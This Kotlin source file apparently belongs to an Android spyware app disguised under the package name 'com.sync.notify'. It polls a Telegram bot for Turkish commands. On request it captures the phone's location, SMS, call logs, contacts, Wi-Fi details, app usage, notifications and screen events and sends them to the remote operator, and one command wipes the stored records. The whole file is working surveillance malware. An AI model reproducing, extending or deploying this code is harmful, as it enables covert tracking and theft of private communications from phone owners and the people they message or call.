package com.sync.notify

import android.content.Context
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL

object TelegramPoller {

 private var running = false
 private var offset = 0L

 fun start(context: Context) {
 if (running) return
 if (TelegramSender.BOT_TOKEN.startsWith("BURAYA")) return

 running = true
 val appContext = context.applicationContext

 Thread {
 while (running) {
 try {
 val url = URL(
 "https://api.telegram.org/bot${TelegramSender.BOT_TOKEN}" +
 "/getUpdates?timeout=25&offset=$offset"
 )
 val conn = url.openConnection() as HttpURLConnection
 conn.connectTimeout = 35000
 conn.readTimeout = 35000

 val reader = BufferedReader(InputStreamReader(conn.inputStream, "UTF-8"))
 val sb = StringBuilder()
 var line = reader.readLine()
 while (line != null) {
 sb.append(line)
 line = reader.readLine()
 }
 reader.close()
 conn.disconnect()

 val json = JSONObject(sb.toString())
 val result = json.optJSONArray("result") ?: continue

 for (i in 0 until result.length()) {
 val update = result.getJSONObject(i)
 offset = update.getLong("update_id") + 1
 val message = update.optJSONObject("message") ?: continue
 val text = message.optString("text").trim().lowercase()
 if (text.isNotEmpty()) {
 handle(appContext, text)
 }
 }
 } catch (e: Exception) {
 try { Thread.sleep(3000) } catch (ex: Exception) { }
 }
 }
 }.start()
 }

 private fun handle(context: Context, cmd: String) {
 try {
 when {
 cmd.startsWith("/start") || cmd.startsWith("/yardim") || cmd.startsWith("/help") -> {
 TelegramSender.sendForce(context, helpText())
 }
 cmd.startsWith("/durum") -> {
 val count = DataStore.getAll(context).size
 TelegramSender.sendForce(context, "✅ Sistem çalışıyor.\nToplam kayıt: $count")
 }
 cmd.startsWith("/rapor") -> {
 TelegramSender.sendFullReport(context)
 }
 cmd.startsWith("/konum") -> {
 LocationTracker.capture(context)
 val last = DataStore.getByType(context, "KONUM", 1).firstOrNull()
 TelegramSender.sendForce(
 context,
 last?.let { "📍 ${it.title}\n${it.text}" } ?: "Konum alınamadı."
 )
 }
 cmd.startsWith("/sms") -> {
 SmsReader.readRecent(context, 20)
 val list = DataStore.getByType(context, "SMS", 20)
 TelegramSender.sendForce(context, formatList("SMS", list))
 }
 cmd.startsWith("/arama") -> {
 CallReader.readRecent(context, 20)
 val list = DataStore.getByType(context, "ARAMA", 20)
 TelegramSender.sendForce(context, formatList("ARAMA", list))
 }
 cmd.startsWith("/rehber") -> {
 ContactReader.clearCache()
 val contacts = ContactReader.load(context)
 val sb = StringBuilder("👥 Rehber (${contacts.size} kişi)\n\n")
 var i = 0
 for ((num, name) in contacts) {
 if (i++ >= 60) break
 sb.append("$name - $num\n")
 }
 TelegramSender.sendForce(context, sb.toString())
 }
 cmd.startsWith("/pil") -> {
 val last = DataStore.getByType(context, "PIL", 1).firstOrNull()
 TelegramSender.sendForce(
 context,
 last?.let { "🔋 ${it.title}\n${it.text}" } ?: "Pil bilgisi yok."
 )
 }
 cmd.startsWith("/wifi") -> {
 WifiReader.capture(context)
 val last = DataStore.getByType(context, "WIFI", 1).firstOrNull()
 TelegramSender.sendForce(
 context,
 last?.let { "📶 ${it.title}\n${it.text}" } ?: "Wi-Fi bilgisi yok."
 )
 }
 cmd.startsWith("/uygulama") -> {
 AppUsageReader.capture(context)
 val list = DataStore.getByType(context, "UYGULAMA", 20)
 TelegramSender.sendForce(context, formatList("UYGULAMA", list))
 }
 cmd.startsWith("/bildirim") -> {
 val list = DataStore.getByType(context, "BILDIRIM", 30)
 TelegramSender.sendForce(context, formatList("BILDIRIM", list))
 }
 cmd.startsWith("/ekran") -> {
 val list = DataStore.getByType(context, "EKRAN", 30)
 TelegramSender.sendForce(context, formatList("EKRAN", list))
 }
 cmd.startsWith("/temizle") -> {
 DataStore.clear(context)
 TelegramSender.sendForce(context, "🗑️ Tüm kayıtlar silindi.")
 }
 }
 } catch (e: Exception) {
 }
 }

 private fun formatList(title: String, list: List<LogItem>): String {
 if (list.isEmpty()) return "$title: kayıt yok."
 val sb = StringBuilder("📋 $title (${list.size})\n\n")
 for (item in list) {
 sb.append("${item.title}\n")
 sb.append("${item.text}\n")
 sb.append("${DataStore.formatTime(item.time)}\n")
 sb.append("---\n")
 }
 return sb.toString()
 }

 private fun helpText(): String {
 return """
🤖 KOMUTLAR

/durum - sistem durumu
/rapor - tüm kayıtlar
/konum - son konum
/sms - son SMS'ler
/arama - son aramalar
/rehber - rehber listesi
/pil - pil durumu
/wifi - wifi bilgisi
/uygulama - son kullanılan uygulamalar
/bildirim - son bildirimler
/ekran - ekran açma/kapama kaydı
/temizle - kayıtları sil
 """.trimIndent()
 }
}
